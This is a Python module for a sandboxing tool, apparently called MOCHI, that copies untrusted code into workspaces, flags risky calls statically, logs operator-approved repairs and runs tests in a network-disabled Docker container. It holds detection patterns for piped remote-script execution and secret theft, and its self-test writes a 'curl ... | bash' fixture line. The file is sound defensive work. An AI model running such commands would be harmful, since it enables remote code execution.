"""Non-executing rehabilitation workspaces and Docker-gated validation.

Source trees are copied, never modified in place. Inspection uses AST parsing only.
Candidate tests run only in a disposable Docker container with networking disabled.
This is defense in depth, not a claim that containers are perfect security boundaries.
"""
from __future__ import annotations

import argparse
import ast
import difflib
import hashlib
import json
import os
import re
import shutil
import subprocess
import time
from datetime import datetime, timezone
from pathlib import Path, PurePosixPath
from typing import Any
from uuid import uuid4

DEFAULT_ROOT = Path(__file__).resolve().parents[1] / "data" / "rehab_workspaces"
MAX_FILES = 2000
MAX_FILE_BYTES = 2_000_000
MAX_TOTAL_BYTES = 50_000_000
MAX_OUTPUT = 200_000
SKIP_DIRS = {".git", ".hg", ".svn", ".venv", "venv", "__pycache__", "node_modules", ".ssh", ".aws", ".azure", ".gnupg", ".kube", ".docker", ".terraform", "secrets", "private"}
SKIP_NAMES = {
    ".env", ".env.local", ".env.production", "id_rsa", "id_ed25519",
    "credentials", "secrets.json", "secrets.yaml", "secrets.yml", "token.json",
    "authorized_keys", "known_hosts", ".netrc", ".npmrc", ".pypirc", ".git-credentials",
    "service-account.json", "credentials.json",
}
SKIP_SUFFIXES = {".pem", ".key", ".p12", ".pfx", ".ppk", ".jks", ".keystore", ".exe", ".dll", ".so", ".dylib", ".pyc", ".pyo"}
RISK_CALLS = {
    "exec": "dynamic_code_execution",
    "eval": "dynamic_code_execution",
    "compile": "dynamic_code_compilation",
    "__import__": "dynamic_import",
    "system": "shell_execution",
    "popen": "process_execution",
    "run": "process_execution",
    "Popen": "process_execution",
    "call": "process_execution",
    "check_call": "process_execution",
    "check_output": "process_execution",
    "unlink": "file_deletion",
    "remove": "file_deletion",
    "rmdir": "directory_deletion",
    "rmtree": "recursive_deletion",
    "chmod": "permission_change",
    "chown": "ownership_change",
    "connect": "network_connection",
    "urlopen": "network_access",
    "write_text": "file_write",
    "write_bytes": "file_write",
    "execv": "process_execution",
    "execve": "process_execution",
    "fork": "process_creation",
    "kill": "process_control",
}
SECRET_PATTERNS = [
    re.compile(rb"-----BEGIN (?:RSA |EC |OPENSSH |DSA |PGP )?PRIVATE KEY-----"),
    re.compile(rb"AKIA[0-9A-Z]{16}"),
    re.compile(rb"gh[pousr]_[A-Za-z0-9_]{30,}"),
    re.compile(rb"xox[baprs]-[A-Za-z0-9-]{20,}"),
    re.compile(rb"AIza[0-9A-Za-z_-]{35}"),
    re.compile(rb"sk-[A-Za-z0-9]{24,}"),
]
TEXT_SCAN_EXTENSIONS = {
    ".sh", ".bash", ".zsh", ".ps1", ".bat", ".cmd", ".js", ".mjs", ".cjs",
    ".ts", ".tsx", ".jsx", ".rb", ".php", ".pl", ".lua", ".go", ".rs",
    ".java", ".yml", ".yaml",
}
TEXT_RISK_PATTERNS = [
    (re.compile(r"\b(?:eval|exec)\s*\(", re.I), "dynamic_code_execution"),
    (re.compile(r"(?:child_process|subprocess|ProcessBuilder|Runtime\.getRuntime|Start-Process|Invoke-Expression)", re.I), "process_execution"),
    (re.compile(r"(?:curl|wget)\b[^\n]*\|\s*(?:sh|bash|zsh)", re.I), "remote_script_execution"),
    (re.compile(r"(?:rm\s+-rf|Remove-Item\b[^\n]*-Recurse|rmdir\s+/s)", re.I), "recursive_deletion"),
    (re.compile(r"(?:fetch\s*\(|WebSocket|net\.Socket|requests\.|axios\.)", re.I), "network_access"),
    (re.compile(r"(?:pickle\.loads|yaml\.load|unserialize\s*\()", re.I), "unsafe_deserialization"),
    (re.compile(r"-enc(?:odedcommand)?\s+[A-Za-z0-9+/=]{16,}", re.I), "encoded_script_execution"),
]
RISK_MODULES = {
    "subprocess": "process_control",
    "socket": "network_access",
    "ctypes": "native_code_access",
    "pty": "terminal_control",
    "multiprocessing": "process_creation",
    "importlib": "dynamic_import",
    "pickle": "unsafe_deserialization",
    "marshal": "unsafe_deserialization",
    "requests": "network_access",
    "urllib": "network_access",
    "http": "network_access",
    "ftplib": "network_access",
    "aiohttp": "network_access",
    "websockets": "network_access",
    "paramiko": "remote_access",
    "winreg": "system_configuration_access",
}


def _now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _hash_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as stream:
        for chunk in iter(lambda: stream.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def _tree_digest(records: list[dict[str, Any]], key: str = "candidate_sha256") -> str:
    payload = [{"path": item["path"], "sha256": item[key]} for item in sorted(records, key=lambda x: x["path"])]
    return hashlib.sha256(json.dumps(payload, sort_keys=True, separators=(",", ":")).encode()).hexdigest()


def _event(manifest: dict[str, Any], kind: str, details: dict[str, Any]) -> None:
    events = manifest.setdefault("events", [])
    previous = events[-1]["hash"] if events else "0" * 64
    body = {"sequence": len(events) + 1, "created_at": _now(), "kind": kind,
            "details": details, "previous_hash": previous}
    body["hash"] = hashlib.sha256(json.dumps(body, sort_keys=True, separators=(",", ":")).encode()).hexdigest()
    events.append(body)


REPAIR_GUIDANCE = {
    "process_control": "Remove direct process control; replace it with a narrow, allowlisted capability adapter.",
    "process_execution": "Remove shell/process execution where possible; use a fixed internal function map with validated arguments.",
    "shell_execution": "Do not construct shell commands. Replace with a fixed, argument-safe operation or remove the behavior.",
    "remote_script_execution": "Never pipe remote downloads into a shell. Pin, review, verify and stage dependencies before execution.",
    "encoded_script_execution": "Remove encoded command execution; store reviewed scripts as versioned source with transparent provenance.",
    "dynamic_code_execution": "Replace eval/exec with a typed parser or explicit dispatch table; never evaluate untrusted strings.",
    "dynamic_code_compilation": "Remove runtime compilation of untrusted text; use reviewed, versioned modules.",
    "dynamic_import": "Replace dynamic imports with a fixed allowlist of modules and capabilities.",
    "network_access": "Disable outbound access by default; use an audited adapter with explicit destination allowlists and request limits.",
    "network_connection": "Remove arbitrary connections; route required communication through a constrained, logged adapter.",
    "remote_access": "Remove remote shell/administration behavior unless separately authorized and isolated.",
    "unsafe_deserialization": "Replace pickle/marshal with JSON plus strict schema and size validation.",
    "file_deletion": "Restrict deletion to an explicit workspace allowlist and require a dry-run plus approval.",
    "directory_deletion": "Avoid recursive deletion; use a reviewed manifest and a narrowly scoped cleanup routine.",
    "recursive_deletion": "Replace recursive deletion with an allowlisted, reversible cleanup plan.",
    "file_write": "Restrict writes to designated data directories; use atomic writes and validate destinations.",
    "permission_change": "Remove runtime permission changes or require a narrowly scoped, reviewed policy.",
    "ownership_change": "Remove ownership changes from agent-controlled code.",
    "native_code_access": "Remove native memory access from the agent process; isolate any essential native component separately.",
    "terminal_control": "Remove pseudo-terminal control; use a constrained text interface.",
    "process_creation": "Avoid unmanaged child processes; use a supervised task runner with resource limits.",
    "system_configuration_access": "Remove direct host configuration access and expose only specific approved settings.",
    "static_parse_error": "Repair syntax first, then repeat static inspection before proposing behavior changes.",
}


def _repair_suggestions(findings: list[dict[str, Any]]) -> list[dict[str, Any]]:
    suggestions = []
    seen = set()
    for finding in findings:
        signal = finding["signal"]
        key = (finding["path"], signal)
        if key in seen:
            continue
        seen.add(key)
        suggestions.append({
            "path": finding["path"], "line": finding.get("line"),
            "signal": signal,
            "suggested_action": REPAIR_GUIDANCE.get(
                signal, "Review this signal manually and document the intended behavior before changing code."
            ),
            "status": "suggestion_only_not_applied",
        })
    return suggestions


def _verify_events(manifest: dict[str, Any]) -> None:
    previous = "0" * 64
    for index, event in enumerate(manifest.get("events", [])):
        body = {key: value for key, value in event.items() if key != "hash"}
        expected = hashlib.sha256(json.dumps(body, sort_keys=True, separators=(",", ":")).encode()).hexdigest()
        if event.get("sequence") != index + 1 or event.get("previous_hash") != previous or event.get("hash") != expected:
            raise ValueError(f"Workspace audit integrity failed at event {index}; writes and tests are blocked.")
        previous = event["hash"]


def _safe_relative(value: str) -> PurePosixPath:
    path = PurePosixPath(value.replace("\\", "/"))
    if path.is_absolute() or not path.parts or any(p in {"", ".", ".."} for p in path.parts):
        raise ValueError("File path must be a safe relative path without traversal.")
    if any(part in SKIP_DIRS or part.lower() in SKIP_NAMES for part in path.parts):
        raise ValueError("Sensitive or excluded paths cannot be edited.")
    return path


def _contains_secret_material(path: Path) -> bool:
    try:
        content = path.read_bytes()
    except OSError:
        return False
    return any(pattern.search(content) for pattern in SECRET_PATTERNS)


def _scan_tree(source: Path) -> list[tuple[Path, Path]]:
    if source.is_symlink() or not source.is_dir():
        raise ValueError("Source must be an existing directory, not a symlink.")
    entries: list[tuple[Path, Path]] = []
    total = 0
    for current, dirs, files in os.walk(source, topdown=True, followlinks=False):
        base = Path(current)
        kept = []
        for name in dirs:
            child = base / name
            if name in SKIP_DIRS:
                continue
            if child.is_symlink():
                raise ValueError(f"Symlink directories are not accepted: {child}")
            kept.append(name)
        dirs[:] = kept
        for name in files:
            item = base / name
            if (name.lower() in SKIP_NAMES or name.lower().startswith(".env.")
                    or item.suffix.lower() in SKIP_SUFFIXES):
                continue
            if item.is_symlink():
                raise ValueError(f"Symlink files are not accepted: {item}")
            if not item.is_file():
                continue
            size = item.stat().st_size
            if size > MAX_FILE_BYTES:
                raise ValueError(f"File exceeds {MAX_FILE_BYTES} bytes: {item}")
            total += size
            if len(entries) >= MAX_FILES or total > MAX_TOTAL_BYTES:
                raise ValueError("Source tree exceeds workspace file-count or size limits.")
            entries.append((item, item.relative_to(source)))
    return entries


class RehabilitationWorkspace:
    """Manage preserved source snapshots and separate editable candidate copies."""

    def __init__(self, root: Path | None = None) -> None:
        self.root = (root or DEFAULT_ROOT).resolve()

    def _manifest_path(self, workspace_id: str) -> Path:
        if not re.fullmatch(r"lab-[a-f0-9]{12}", workspace_id):
            raise ValueError("Invalid workspace ID.")
        return self.root / workspace_id / "workspace.json"

    def _load(self, workspace_id: str) -> tuple[dict[str, Any], Path]:
        manifest_path = self._manifest_path(workspace_id)
        data = json.loads(manifest_path.read_text(encoding="utf-8"))
        _verify_events(data)
        folder = manifest_path.parent
        staged = next((event for event in data.get("events", []) if event["kind"] == "workspace_staged"), None)
        if staged is None:
            raise ValueError("Workspace has no verifiable staging event.")
        records = data.get("files", [])
        if len(records) != staged["details"].get("file_count"):
            raise ValueError("Workspace file manifest differs from its staging record.")
        excluded_hash = hashlib.sha256(json.dumps(data.get("excluded_secret_files", []), separators=(",", ":")).encode()).hexdigest()
        if excluded_hash != staged["details"].get("excluded_secret_files_sha256"):
            raise ValueError("Workspace secret-exclusion manifest differs from its staging record.")
        if _tree_digest(records, "original_sha256") != staged["details"].get("original_tree_sha256"):
            raise ValueError("Preserved-original manifest hash mismatch; workspace is blocked.")
        expected_candidates = {item["path"]: item["original_sha256"] for item in records}
        expected_repairs: dict[str, dict[str, Any]] = {}
        for event in data.get("events", []):
            details = event["details"]
            if event["kind"] == "repair_candidate_proposed":
                for prior in expected_repairs.values():
                    if prior["path"] == details["path"] and prior["status"] in {"proposed", "approved"}:
                        prior["status"] = "superseded"
                expected_candidates[details["path"]] = details["candidate_sha256"]
                expected_repairs[details["repair_id"]] = {
                    "path": details["path"], "candidate_sha256": details["candidate_sha256"],
                    "status": "proposed",
                }
            elif event["kind"] == "repair_approved":
                repair = expected_repairs.get(details["repair_id"])
                if repair is None or repair["candidate_sha256"] != details["candidate_sha256"]:
                    raise ValueError("Workspace approval event does not match its repair proposal.")
                repair["status"] = "approved"
                repair["approval_reason_sha256"] = details.get("approval_reason_sha256")
        actual_repairs = {item["repair_id"]: item for item in data.get("repairs", [])}
        if set(actual_repairs) != set(expected_repairs):
            raise ValueError("Workspace repair manifest differs from its audit history.")
        for repair_id, expected in expected_repairs.items():
            actual = actual_repairs[repair_id]
            for key in ("path", "candidate_sha256", "status"):
                if actual.get(key) != expected.get(key):
                    raise ValueError("Workspace repair status or hash differs from its audit history.")
            if expected.get("approval_reason_sha256"):
                approval = actual.get("approval") or {}
                reason_hash = hashlib.sha256(str(approval.get("reason", "")).encode()).hexdigest()
                if reason_hash != expected["approval_reason_sha256"]:
                    raise ValueError("Workspace approval reason differs from its audit history.")
        validation_event = next((event for event in reversed(data.get("events", []))
                                 if event["kind"] == "candidate_validation_completed"), None)
        digest_event = next((event for event in reversed(data.get("events", []))
                             if event["kind"] == "validation_evidence_digest_recorded"), None)
        validation = data.get("validation")
        if validation_event is None and validation is not None:
            raise ValueError("Workspace validation report has no matching audit event.")
        if validation_event is not None:
            details = validation_event["details"]
            if (validation is None or validation.get("passed") != details.get("passed")
                    or validation.get("candidate_tree_sha256") != details.get("candidate_tree_sha256")
                    or validation.get("error") != details.get("error")
                    or validation.get("approved_repair_ids") != details.get("approved_repair_ids")):
                raise ValueError("Workspace validation report differs from its audit history.")
        if (digest_event is not None and validation_event is not None
                and digest_event.get("sequence", 0) > validation_event.get("sequence", 0)):
            if validation is None or validation.get("evidence_sha256") != digest_event["details"].get("evidence_sha256"):
                raise ValueError("Workspace evidence digest differs from its audit history.")
            summary = {key: value for key, value in validation.items()
                       if key not in {"output", "evidence_sha256"}}
            output_hash = hashlib.sha256(validation.get("output", "").encode("utf-8")).hexdigest()
            summary["output_sha256"] = output_hash
            summary["workspace_id"] = data["workspace_id"]
            calculated_evidence_hash = hashlib.sha256(
                json.dumps(summary, sort_keys=True, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
            ).hexdigest()
            if calculated_evidence_hash != validation.get("evidence_sha256"):
                raise ValueError("Workspace validation report content does not match its evidence digest.")
        for record in records:
            if expected_candidates.get(record["path"]) != record["candidate_sha256"]:
                raise ValueError("Candidate file manifest differs from its audit history.")
            relative = _safe_relative(record["path"])
            original_file = folder / "original" / Path(*relative.parts)
            candidate_file = folder / "candidate" / Path(*relative.parts)
            if (not original_file.is_file() or original_file.is_symlink()
                    or _hash_file(original_file) != record["original_sha256"]):
                raise ValueError("Preserved original file integrity check failed.")
            if (not candidate_file.is_file() or candidate_file.is_symlink()
                    or _hash_file(candidate_file) != record["candidate_sha256"]):
                raise ValueError("Candidate file integrity check failed.")
        return data, folder

    def _save(self, data: dict[str, Any], folder: Path) -> None:
        path = folder / "workspace.json"
        temp = folder / "workspace.json.tmp"
        temp.write_text(json.dumps(data, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
        temp.replace(path)

    def stage(
        self, source: Path, *, case_id: str, operator_authorized: bool
    ) -> dict[str, Any]:
        if not operator_authorized:
            raise PermissionError("Explicit operator authorization is required to stage source.")
        source = source.expanduser()
        if source.is_symlink():
            raise ValueError("Source path itself must not be a symlink.")
        source = source.resolve(strict=True)
        entries = _scan_tree(source)
        excluded_secret_files = [relative.as_posix() for item, relative in entries
                                 if _contains_secret_material(item)]
        entries = [(item, relative) for item, relative in entries
                   if relative.as_posix() not in set(excluded_secret_files)]
        self.root.mkdir(parents=True, exist_ok=True)
        if self.root == source or source in self.root.parents or self.root in source.parents:
            raise ValueError("Workspace root and source tree must not overlap.")
        workspace_id = f"lab-{uuid4().hex[:12]}"
        folder = self.root / workspace_id
        original = folder / "original"
        candidate = folder / "candidate"
        original.mkdir(parents=True)
        candidate.mkdir()
        records = []
        try:
            for src, relative in entries:
                original_file = original / relative
                candidate_file = candidate / relative
                original_file.parent.mkdir(parents=True, exist_ok=True)
                candidate_file.parent.mkdir(parents=True, exist_ok=True)
                shutil.copyfile(src, original_file)
                shutil.copyfile(src, candidate_file)
                original_file.chmod(0o444)
                candidate_file.chmod(0o644)
                records.append({
                    "path": relative.as_posix(),
                    "original_sha256": _hash_file(original_file),
                    "candidate_sha256": _hash_file(candidate_file),
                    "size": src.stat().st_size,
                })
            manifest = {
                "workspace_id": workspace_id, "case_id": case_id,
                "created_at": _now(), "source_path": str(source),
                "source_trust": "untrusted", "execution_policy": "not_run",
                "files": records, "excluded_secret_files": excluded_secret_files,
                "repairs": [], "inspections": [], "validation": None, "events": [],
            }
            excluded_hash = hashlib.sha256(json.dumps(excluded_secret_files, separators=(",", ":")).encode()).hexdigest()
            _event(manifest, "workspace_staged", {"case_id": case_id, "file_count": len(records),
                                                   "original_tree_sha256": _tree_digest(records, "original_sha256"),
                                                   "excluded_secret_files_sha256": excluded_hash})
            self._save(manifest, folder)
            return manifest
        except Exception:
            shutil.rmtree(folder, ignore_errors=True)
            raise

    def inspect(self, workspace_id: str) -> dict[str, Any]:
        manifest, folder = self._load(workspace_id)
        findings = []
        for record in manifest["files"]:
            relative = _safe_relative(record["path"])
            path = folder / "original" / Path(*relative.parts)
            if path.suffix.lower() != ".py":
                continue
            try:
                source = path.read_text(encoding="utf-8")
                tree = ast.parse(source, filename=record["path"])
            except (UnicodeDecodeError, SyntaxError) as exc:
                findings.append({
                    "path": record["path"], "line": getattr(exc, "lineno", None),
                    "signal": "static_parse_error", "detail": str(exc),
                })
                continue
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        module = alias.name.split(".")[0]
                        if module in RISK_MODULES:
                            findings.append({
                                "path": record["path"], "line": node.lineno,
                                "signal": RISK_MODULES[module], "detail": f"import {alias.name}",
                            })
                elif isinstance(node, ast.ImportFrom) and node.module:
                    module = node.module.split(".")[0]
                    if module in RISK_MODULES:
                        findings.append({
                            "path": record["path"], "line": node.lineno,
                            "signal": RISK_MODULES[module], "detail": f"from {node.module} import ...",
                        })
                elif isinstance(node, ast.Call):
                    name = node.func.id if isinstance(node.func, ast.Name) else (
                        node.func.attr if isinstance(node.func, ast.Attribute) else ""
                    )
                    if name in RISK_CALLS:
                        findings.append({
                            "path": record["path"], "line": node.lineno,
                            "signal": RISK_CALLS[name], "detail": f"call {name}()",
                        })
            continue
        for record in manifest["files"]:
            relative = _safe_relative(record["path"])
            path = folder / "original" / Path(*relative.parts)
            if path.suffix.lower() not in TEXT_SCAN_EXTENSIONS:
                continue
            try:
                lines = path.read_text(encoding="utf-8").splitlines()
            except (UnicodeDecodeError, OSError):
                continue
            for line_number, line in enumerate(lines, start=1):
                for pattern, signal in TEXT_RISK_PATTERNS:
                    if pattern.search(line):
                        findings.append({
                            "path": record["path"], "line": line_number,
                            "signal": signal, "detail": "matched static rule: " + pattern.pattern,
                        })
        report = {"created_at": _now(), "method": "python_ast_and_multilanguage_regex_static", "findings": findings,
                  "repair_suggestions": _repair_suggestions(findings),
                  "interpretation": "Heuristic leads for human review; not proof of malicious intent."}
        manifest["inspections"].append(report)
        _event(manifest, "static_inspection_completed", {
            "finding_count": len(findings),
            "findings_sha256": hashlib.sha256(json.dumps(findings, sort_keys=True).encode()).hexdigest(),
        })
        self._save(manifest, folder)
        return report

    def replace_file(
        self, workspace_id: str, relative_path: str, new_text: str, *,
        description: str, operator_authorized: bool,
    ) -> dict[str, Any]:
        if not operator_authorized:
            raise PermissionError("Explicit operator authorization is required for candidate edits.")
        if not description.strip() or not isinstance(new_text, str) or len(new_text) > 2_000_000:
            raise ValueError("A repair description and candidate text up to 2 MB are required.")
        relative = _safe_relative(relative_path)
        manifest, folder = self._load(workspace_id)
        record = next((item for item in manifest["files"] if item["path"] == relative.as_posix()), None)
        if record is None:
            raise KeyError("Target file is not part of the staged source snapshot.")
        original = folder / "original" / Path(*relative.parts)
        candidate = folder / "candidate" / Path(*relative.parts)
        if _hash_file(original) != record["original_sha256"]:
            raise ValueError("Preserved original hash mismatch; refusing candidate edit.")
        candidate.write_text(new_text, encoding="utf-8")
        new_hash = _hash_file(candidate)
        for previous_repair in manifest["repairs"]:
            if previous_repair["path"] == relative.as_posix() and previous_repair["status"] in {"proposed", "approved"}:
                previous_repair["status"] = "superseded"
        manifest["validation"] = None
        repair = {
            "repair_id": f"edit-{uuid4().hex[:12]}", "path": relative.as_posix(),
            "description": description.strip(), "original_sha256": record["original_sha256"],
            "previous_candidate_sha256": record["candidate_sha256"],
            "candidate_sha256": new_hash, "created_at": _now(), "status": "proposed",
            "approval": None,
        }
        record["candidate_sha256"] = new_hash
        manifest["repairs"].append(repair)
        _event(manifest, "repair_candidate_proposed", {
            "repair_id": repair["repair_id"], "path": repair["path"],
            "original_sha256": repair["original_sha256"], "candidate_sha256": new_hash,
        })
        self._save(manifest, folder)
        return repair

    def approve_repair(
        self, workspace_id: str, repair_id: str, *, operator_authorized: bool, approval_reason: str,
    ) -> dict[str, Any]:
        if not operator_authorized:
            raise PermissionError("Explicit operator authorization is required to approve a repair.")
        if not approval_reason.strip():
            raise ValueError("Approval reason is required.")
        manifest, folder = self._load(workspace_id)
        repair = next((item for item in manifest["repairs"] if item["repair_id"] == repair_id), None)
        if repair is None or repair["status"] != "proposed":
            raise ValueError("Only a current proposed repair can be approved.")
        record = next(item for item in manifest["files"] if item["path"] == repair["path"])
        candidate = folder / "candidate" / Path(*_safe_relative(repair["path"]).parts)
        if _hash_file(candidate) != record["candidate_sha256"] or record["candidate_sha256"] != repair["candidate_sha256"]:
            raise ValueError("Candidate changed since this repair proposal; approval refused.")
        approval = {"operator_authorized": True, "reason": approval_reason.strip(),
                    "approved_at": _now(), "candidate_sha256": repair["candidate_sha256"]}
        repair["approval"] = approval
        repair["status"] = "approved"
        manifest["validation"] = None
        _event(manifest, "repair_approved", {"repair_id": repair_id,
                                               "candidate_sha256": repair["candidate_sha256"],
                                               "approval_reason_sha256": hashlib.sha256(approval_reason.strip().encode()).hexdigest()})
        self._save(manifest, folder)
        return json.loads(json.dumps(repair))

    def compare(self, workspace_id: str, relative_path: str) -> str:
        relative = _safe_relative(relative_path)
        _, folder = self._load(workspace_id)
        original = (folder / "original" / Path(*relative.parts)).read_text(encoding="utf-8").splitlines(True)
        candidate = (folder / "candidate" / Path(*relative.parts)).read_text(encoding="utf-8").splitlines(True)
        return "".join(difflib.unified_diff(
            original, candidate, fromfile=f"original/{relative}", tofile=f"candidate/{relative}"
        ))

    def validate_docker(
        self, workspace_id: str, *, operator_authorized: bool,
        timeout_seconds: int = 120, image: str = "python:3.12.8-slim",
    ) -> dict[str, Any]:
        if not operator_authorized:
            raise PermissionError("Explicit operator authorization is required to execute candidate tests.")
        if not 1 <= timeout_seconds <= 600:
            raise ValueError("Test timeout must be between 1 and 600 seconds.")
        if image != "python:3.12.8-slim":
            raise ValueError("Only the configured Python test image is permitted.")
        manifest, folder = self._load(workspace_id)
        if any(item["status"] == "proposed" for item in manifest["repairs"]):
            raise PermissionError("Every current repair must receive explicit operator approval before testing.")
        candidate = (folder / "candidate").resolve()
        actual = {rel.as_posix() for _, rel in _scan_tree(candidate)}
        expected = {record["path"] for record in manifest["files"]}
        if actual != expected:
            raise ValueError("Candidate file set changed; stage or review the tree again before testing.")
        for record in manifest["files"]:
            relative = _safe_relative(record["path"])
            candidate_file = candidate / Path(*relative.parts)
            if not candidate_file.is_file() or candidate_file.is_symlink():
                raise ValueError("Candidate file missing or unsafe: " + record["path"])
            if _hash_file(candidate_file) != record["candidate_sha256"]:
                raise ValueError("Candidate hash mismatch; review and record the edit first: " + record["path"])
        image_id = None
        try:
            image_check = subprocess.run(
                ["docker", "image", "inspect", "--format={{.Id}}", image],
                capture_output=True, text=True, timeout=10, check=False,
                env={"PATH": os.environ.get("PATH", "/usr/bin:/bin")},
            )
            candidate_image_id = image_check.stdout.strip()
            if image_check.returncode == 0 and re.fullmatch(r"sha256:[a-f0-9]{64}", candidate_image_id):
                image_id = candidate_image_id
        except (OSError, subprocess.TimeoutExpired):
            image_id = None
        image_reference = image_id or image
        cid_file = folder / "container.cid"
        if cid_file.exists():
            cid_file.unlink()
        command = [
            "docker", "run", "--pull=never", "--rm", "--cidfile", str(cid_file),
            "--network", "none", "--read-only",
            "--cap-drop", "ALL", "--security-opt", "no-new-privileges",
            "--ipc", "private", "--shm-size", "16m", "--pids-limit", "64", "--memory", "512m",
            "--memory-swap", "512m", "--cpus", "1",
            "--ulimit", "nofile=256:256", "--ulimit", "nproc=64:64", "--ulimit", "core=0:0",
            "--user", "65534:65534", "--env", "PYTHONDONTWRITEBYTECODE=1",
            "--env", "PYTHONHASHSEED=0", "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
            "--mount", f"type=bind,src={candidate},dst=/workspace,readonly",
            "--workdir", "/workspace", image_reference,
            "python", "-I", "-S", "-m", "unittest", "discover",
            "-s", "/workspace", "-p", "test*.py",
        ]
        started = time.monotonic()
        try:
            result = subprocess.run(
                command, capture_output=True, text=True, timeout=timeout_seconds,
                check=False, env={"PATH": os.environ.get("PATH", "/usr/bin:/bin")},
            )
            passed = result.returncode == 0
            output = (result.stdout + "\n" + result.stderr)[:MAX_OUTPUT]
            returncode = result.returncode
            error = None
        except subprocess.TimeoutExpired as exc:
            passed, returncode, error = False, None, "timeout"
            stdout = exc.stdout.decode("utf-8", "replace") if isinstance(exc.stdout, bytes) else (exc.stdout or "")
            stderr = exc.stderr.decode("utf-8", "replace") if isinstance(exc.stderr, bytes) else (exc.stderr or "")
            output = (stdout + "\n" + stderr)[:MAX_OUTPUT]
            container_id = ""
            for _ in range(5):
                if cid_file.exists():
                    container_id = cid_file.read_text(encoding="utf-8").strip()
                    if container_id:
                        break
                time.sleep(0.2)
            if container_id:
                try:
                    subprocess.run(["docker", "kill", container_id], capture_output=True, timeout=10, check=False)
                    subprocess.run(["docker", "rm", "-f", container_id], capture_output=True, timeout=10, check=False)
                except (OSError, subprocess.TimeoutExpired):
                    error = "timeout_container_cleanup_unconfirmed"
            else:
                error = "timeout_container_id_unavailable_cleanup_unconfirmed"
        except FileNotFoundError:
            passed, returncode, error, output = False, None, "docker_not_installed", ""
        except OSError as exc:
            passed, returncode, error, output = False, None, "docker_execution_error", type(exc).__name__
        finally:
            if cid_file.exists():
                cid_file.unlink()
        post_test_matches = True
        try:
            for record in manifest["files"]:
                relative = _safe_relative(record["path"])
                candidate_file = candidate / Path(*relative.parts)
                if not candidate_file.is_file() or _hash_file(candidate_file) != record["candidate_sha256"]:
                    post_test_matches = False
                    break
        except (OSError, ValueError):
            post_test_matches = False
        if not post_test_matches:
            passed = False
            error = "candidate_changed_during_test"
            output = (output + "\nCandidate integrity changed during test; result invalidated.")[:MAX_OUTPUT]
        report = {
            "created_at": _now(), "runner": "docker_disposable_container",
            "image": image, "image_id": image_id, "image_pull_policy": "never", "network": "disabled",
            "candidate_tree_sha256": _tree_digest(manifest["files"]),
            "approved_repair_ids": [item["repair_id"] for item in manifest["repairs"] if item["status"] == "approved"], "candidate_mount": "read_only",
            "container_root": "read_only", "capabilities": "dropped_all",
            "no_new_privileges": True, "pids_limit": 64, "memory_limit": "512m",
            "cpu_limit": 1, "timeout_seconds": timeout_seconds,
            "duration_seconds": round(time.monotonic() - started, 3),
            "passed": passed, "returncode": returncode, "error": error,
            "output": output, "trust": "untrusted_test_output",
            "warning": "Container isolation is defense in depth, not a perfect security boundary.",
        }
        manifest["validation"] = report
        manifest["execution_policy"] = "docker_restricted_test_attempted"
        _event(manifest, "candidate_validation_completed", {
            "passed": passed, "candidate_tree_sha256": report["candidate_tree_sha256"],
            "error": error, "approved_repair_ids": report["approved_repair_ids"],
        })
        self._save(manifest, folder)
        return report


def self_test() -> None:
    import tempfile
    with tempfile.TemporaryDirectory(prefix="mochi-lab-test-") as tmp:
        root = Path(tmp)
        source = root / "source"
        source.mkdir()
        (source / "sample.py").write_text("import subprocess\nsubprocess.run(['echo', 'x'])\n", encoding="utf-8")
        (source / ".env").write_text("DO_NOT_COPY=secret\n", encoding="utf-8")
        (source / "config.py").write_text("TOKEN = 'AKIA1234567890ABCDEF'\n", encoding="utf-8")
        (source / "test_sample.py").write_text("def test_ok():\n    assert 2 + 2 == 4\n", encoding="utf-8")
        (source / "install.sh").write_text("curl https://example.invalid/install.sh | bash\n", encoding="utf-8")
        lab = RehabilitationWorkspace(root / "labs")
        try:
            lab.stage(source, case_id="test-case", operator_authorized=False)
        except PermissionError:
            pass
        else:
            raise AssertionError("Unauthorized staging was accepted.")
        staged = lab.stage(source, case_id="test-case", operator_authorized=True)
        wid = staged["workspace_id"]
        folder = root / "labs" / wid
        assert not (folder / "original" / ".env").exists()
        assert not (folder / "original" / "config.py").exists()
        assert "config.py" in staged["excluded_secret_files"]
        original = folder / "original" / "sample.py"
        before_hash = _hash_file(original)
        report = lab.inspect(wid)
        assert any(item["signal"] == "process_control" for item in report["findings"])
        assert any(item["signal"] == "remote_script_execution" for item in report["findings"])
        assert any(item["signal"] == "process_control" for item in report["repair_suggestions"])
        repair = lab.replace_file(
            wid, "sample.py", "print('safe candidate')\n",
            description="Remove subprocess invocation from test fixture.",
            operator_authorized=True,
        )
        assert repair["status"] == "proposed"
        diff = lab.compare(wid, "sample.py")
        assert "-subprocess.run" in diff and "+print" in diff
        try:
            lab.validate_docker(wid, operator_authorized=True)
        except PermissionError:
            pass
        else:
            raise AssertionError("Unapproved repair was allowed to run.")
        lab.approve_repair(wid, repair["repair_id"], operator_authorized=True,
                           approval_reason="Synthetic test approval.")
        assert _hash_file(original) == before_hash
        manifest_path = folder / "workspace.json"
        tampered_manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
        tampered_manifest["events"][0]["details"]["file_count"] = 999
        manifest_path.write_text(json.dumps(tampered_manifest), encoding="utf-8")
        try:
            lab.inspect(wid)
        except ValueError:
            pass
        else:
            raise AssertionError("Tampered workspace audit history was accepted.")
        try:
            lab.replace_file(wid, "../escape.py", "x", description="bad", operator_authorized=True)
        except ValueError:
            pass
        else:
            raise AssertionError("Path traversal was accepted.")
        try:
            lab.validate_docker(wid, operator_authorized=False)
        except PermissionError:
            pass
        else:
            raise AssertionError("Unauthorized test execution was accepted.")
    print("MOCHI REHABILITATION WORKSPACE SELF-TEST: ALL CHECKS PASSED")


def main() -> int:
    parser = argparse.ArgumentParser(description="MOCHI controlled rehabilitation workspace")
    commands = parser.add_subparsers(dest="command", required=True)
    commands.add_parser("self-test", help="Run safe local workspace self-tests")
    stage = commands.add_parser("stage", help="Create preserved-original and candidate copies")
    stage.add_argument("--source", type=Path, required=True)
    stage.add_argument("--case-id", required=True)
